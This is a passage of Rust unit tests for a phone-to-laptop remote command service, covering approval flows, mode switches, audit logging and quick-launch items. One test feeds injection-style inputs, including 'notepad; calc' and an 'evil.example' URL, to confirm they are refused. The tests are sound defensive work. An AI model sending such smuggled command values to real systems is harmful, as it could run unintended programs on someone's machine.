    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert!(
        matches!(&lock(&r.os.runs)[0], RunPlan::Shell { timeout, .. } if *timeout == Duration::from_secs(5))
    );
    r.svc.set_timeout(100_000);
    assert_eq!(r.svc.config().timeout_secs, MAX_TIMEOUT_SECS);
    r.svc.set_timeout(0);
    assert_eq!(r.svc.config().timeout_secs, MIN_TIMEOUT_SECS);
    let bad = rig_with(
        CmdConfig {
            timeout_secs: 99_999,
            registered: vec![reg("A!")],
            ..on(Mode::Safe, Via::Laptop)
        },
        true,
    );
    assert_eq!(bad.svc.config().timeout_secs, MAX_TIMEOUT_SECS);
    assert!(
        bad.svc.config().registered.is_empty(),
        "망가진 등록 목록은 버린다"
    );
}

#[test]
fn turning_off_or_switching_mode_denies_waiting_approval() {
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "echo a");
    r.svc.set_enabled(false);
    assert!(r.svc.view().pending.is_none());
    assert_eq!(
        r.cap.statuses("req00001").last().unwrap(),
        "error:cancelled"
    );
    assert_eq!(*lock(&r.phone.cancelled), ["ph1"]);
    run_req(&r, "req00002", "echo b");
    assert_eq!(r.cap.statuses("req00002"), ["error:disabled"]);

    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "echo a");
    r.svc.set_mode(Mode::Safe);
    assert!(r.svc.view().pending.is_none());
    assert!(lock(&r.os.runs).is_empty());
}

#[test]
fn audit_log_has_hash_head_and_result_and_is_persisted() {
    let r = rig(Mode::Free, Via::Laptop);
    let text = format!("echo {}", "가".repeat(100));
    run_req(&r, "req00001", &text);
    r.svc.laptop_decide("req00001", true, false).unwrap();
    let a = &r.svc.view().audit[0];
    assert_eq!(a.device, "폰-d1");
    assert_eq!(a.kind, "free");
    assert_eq!(a.hash, hash16(&text));
    assert_eq!(a.hash.len(), 16);
    assert_eq!(a.head.chars().count(), 80);
    assert!(text.starts_with(&a.head));
    assert_eq!(a.result, "exit 0");
    assert_eq!(a.at_ms, 1_700_000_000_000);
    let line = lock(&r.os.audit)[0].clone();
    assert_eq!(serde_json::from_str::<AuditEntry>(&line).unwrap(), *a);
    // 명령 전체는 기록에 없다.
    assert!(!line.contains(&"가".repeat(100)));
}

#[test]
fn audit_is_loaded_and_capped() {
    struct Pre;
    impl CmdOs for Pre {
        fn run(&self, _p: &RunPlan, _c: &AtomicBool) -> RunOut {
            RunOut::default()
        }
        fn open_url(&self, _u: &str) -> bool {
            true
        }
        fn lock_screen(&self) -> bool {
            true
        }
        fn volume(&self, _v: Volume) -> bool {
            true
        }
        fn wall_ms(&self) -> u64 {
            1
        }
        fn device_name(&self, id: &str) -> String {
            id.into()
        }
        fn audit_load(&self) -> Vec<String> {
            let mut v: Vec<String> = (0..300)
                .map(|i| {
                    serde_json::to_string(&AuditEntry {
                        at_ms: i,
                        device: "d".into(),
                        kind: "free".into(),
                        hash: "0".into(),
                        head: "h".into(),
                        result: "r".into(),
                    })
                    .unwrap()
                })
                .collect();
            v.push("깨진 줄".into());
            v
        }
    }
    let cap = Arc::new(Cap {
        msgs: Mutex::new(Vec::new()),
    });
    let svc = CmdService::new(
        Arc::new(Pre),
        cap,
        Arc::new(FakeUi(AtomicUsize::new(0))),
        Arc::new(FakePhone::default()),
        CmdConfig::default(),
    );
    let v = svc.view();
    assert_eq!(v.audit.len(), 100); // 화면에는 최근 100개
    assert_eq!(v.audit[0].at_ms, 299);
}

#[test]
fn list_reports_mode_and_registered_ids_only() {
    let r = rig_with(
        CmdConfig {
            registered: vec![reg("notes")],
            ..on(Mode::Safe, Via::Laptop)
        },
        true,
    );
    r.svc
        .handle("d1", &json!({"req": "list0001", "kind": "list"}));
    let m = r.cap.last();
    assert_eq!(m["status"], "list");
    assert_eq!(m["mode"], "safe");
    assert_eq!(m["max_chars"], 2000);
    assert_eq!(
        m["registered"],
        json!([{"id": "notes", "name": "이름 notes"}])
    );
    assert!(
        !m.to_string().contains("a.txt") && m["registered"][0].get("program").is_none(),
        "프로그램 경로·인자는 폰에 알리지 않는다"
    );
}

#[test]
fn handler_only_takes_cmd_req_and_advertises_feature() {
    let r = rig(Mode::Safe, Via::Laptop);
    let h = CmdHandler(r.svc.clone());
    assert_eq!(h.features(), ["cmd"]);
    let m = Message::Other(
        MsgType::CmdReq,
        json!({"req": "req00001", "kind": "safe", "action": "lock"}),
    );
    assert!(!h.on_frame("d1", MsgType::QuickSend, Flags::control(), 0, &m));
    assert!(h.on_frame(
        "d1",
        MsgType::CmdReq,
        Flags::control().with_response(),
        0,
        &m
    ));
    assert_eq!(
        r.os.locks.load(Ordering::SeqCst),
        0,
        "응답 프레임은 요청으로 처리하지 않는다"
    );
    assert!(h.on_frame("d1", MsgType::CmdReq, Flags::control(), 0, &m));
    assert_eq!(r.os.locks.load(Ordering::SeqCst), 1);
}

#[test]
fn msgtype_numbers_are_stable() {
    assert_eq!(MsgType::CmdReq.as_u16(), 0x0D01);
    assert_eq!(MsgType::CmdState.as_u16(), 0x0D02);
    assert_eq!(MsgType::from_u16(0x0D01), Some(MsgType::CmdReq));
    assert_eq!(MsgType::from_u16(0x0D02), Some(MsgType::CmdState));
}

// ───────── 빠른 실행 · 결과 설명 ─────────

#[test]
fn list_reports_quick_items_with_ids_and_names_only() {
    let r = rig(Mode::Free, Via::Laptop);
    r.svc
        .handle("d1", &json!({"req": "req00001", "kind": "list"}));
    let l = r.cap.last();
    let q = l["quick"].as_array().expect("quick 목록");
    assert!(q
        .iter()
        .any(|i| i["id"] == "notepad" && i["name"] == "메모장"));
    assert!(q.iter().all(|i| i.as_object().unwrap().len() == 2));
}

#[test]
fn quick_program_runs_without_approval_in_both_modes_with_fixed_args() {
    for mode in [Mode::Free, Mode::Safe] {
        let r = rig(mode, Via::Laptop);
        safe_req(&r, "req00001", "quick", "snip");
        assert_eq!(r.cap.statuses("req00001"), ["running", "done"]);
        let runs = lock(&r.os.runs).clone();
        assert_eq!(runs.len(), 1);
        match &runs[0] {
            RunPlan::Program { program, args, .. } => {
                assert_eq!(program, "explorer");
                assert_eq!(args, &["ms-screenclip:".to_string()]);
            }
            other => panic!("셸 없이 프로그램이어야 한다: {other:?}"),
        }
        assert!(r.svc.view().pending.is_none());
    }
}

#[test]
fn quick_site_opens_a_fixed_url_without_approval_and_unknown_id_is_refused() {
    let r = rig(Mode::Free, Via::Laptop);
    safe_req(&r, "req00001", "quick", "naver");
    assert_eq!(*lock(&r.os.urls), ["https://www.naver.com"]);
    // 폰이 인자로 다른 주소·프로그램을 끼워 넣을 수 없다: 번호가 목록에 없으면 거절.
    safe_req(&r, "req00002", "quick", "https://evil.example");
    safe_req(&r, "req00003", "quick", "notepad; calc");
    safe_req(&r, "req00004", "quick", "");
    for id in ["req00002", "req00003", "req00004"] {
        assert_eq!(r.cap.statuses(id), ["error:not_found"], "{id}");
    }
    assert_eq!(lock(&r.os.urls).len(), 1);
    assert_eq!(lock(&r.os.runs).len(), 0);
}

#[test]
fn quick_ids_are_unique_and_args_never_contain_user_input() {
    let mut seen = std::collections::HashSet::new();
    for (id, name, act) in QUICK {
        assert!(seen.insert(*id), "중복 번호 {id}");
        assert!(!name.is_empty());
        if let QuickAct::Url(u) = act {
            assert!(valid_url(u), "{u}");
        }
    }
}

#[test]
fn explain_result_gives_a_reason_for_each_failure_kind() {
    assert!(explain_result(Some(0), false, false, false, false, 30).is_none());
    let t = explain_result(None, true, false, false, true, 30).unwrap();
    assert!(t.contains("30초") && t.contains("start"), "{t}");
    assert!(explain_result(Some(9009), false, false, false, true, 30)
        .unwrap()
        .contains("찾지 못했어요"));
    assert!(explain_result(Some(127), false, false, false, true, 30)
        .unwrap()
        .contains("찾지 못했어요"));
    let e = explain_result(Some(1), false, false, false, true, 30).unwrap();
    assert!(
        e.contains("종료 코드 1") && e.contains("출력이 없어"),
        "{e}"
    );
    let e = explain_result(Some(1), false, false, false, false, 30).unwrap();
    assert!(e.contains("아래 출력"), "{e}");
    assert!(explain_result(None, false, true, false, true, 30)
        .unwrap()
        .contains("멈춰서"));
    assert!(explain_result(None, false, false, true, true, 30)
        .unwrap()
        .contains("띄웠어요"));
    assert!(explain_result(None, false, false, false, true, 30).is_some());
}

#[test]
fn explain_spawn_maps_error_kinds() {
    assert!(explain_spawn("spawn: NotFound").contains("찾을 수 없어요"));
    assert!(explain_spawn("spawn: PermissionDenied").contains("권한"));
    assert!(explain_spawn("spawn: Other").contains("시작하지 못했어요"));
}

#[test]
fn approval_message_says_where_to_click_and_what_if_the_window_is_hidden() {
    let m = approval_message(Via::Either, false);
    assert!(
        m.contains("[실행]") && m.contains("지문") && m.contains("작업표시줄"),
        "{m}"
    );
    assert!(approval_message(Via::Laptop, true).contains("위험 확인 칸"));
    assert!(!approval_message(Via::Laptop, false).contains("지문"));
}

#[test]
fn done_message_carries_the_hint_and_launched_flag() {
    let r = rig(Mode::Free, Via::Laptop);
    *lock(&r.os.result) = RunOut {
        exit: Some(9009),
        out: Vec::new(),
        ..RunOut::default()
    };
    run_req(&r, "req00001", "nosuchcommand");
    r.svc.laptop_decide("req00001", true, false).unwrap();
    let d = r.cap.last();
    assert_eq!(d["status"], "done");
    assert_eq!(d["exit"], 9009);
    assert!(d["hint"].as_str().unwrap().contains("찾지 못했어요"));
    *lock(&r.os.result) = RunOut {
        launched: true,
        ..RunOut::default()
    };
    run_req(&r, "req00002", "notepad");
    r.svc.laptop_decide("req00002", true, false).unwrap();
    let d = r.cap.last();
    assert_eq!(d["launched"], true);
    assert!(d["hint"].as_str().unwrap().contains("띄웠어요"));
}
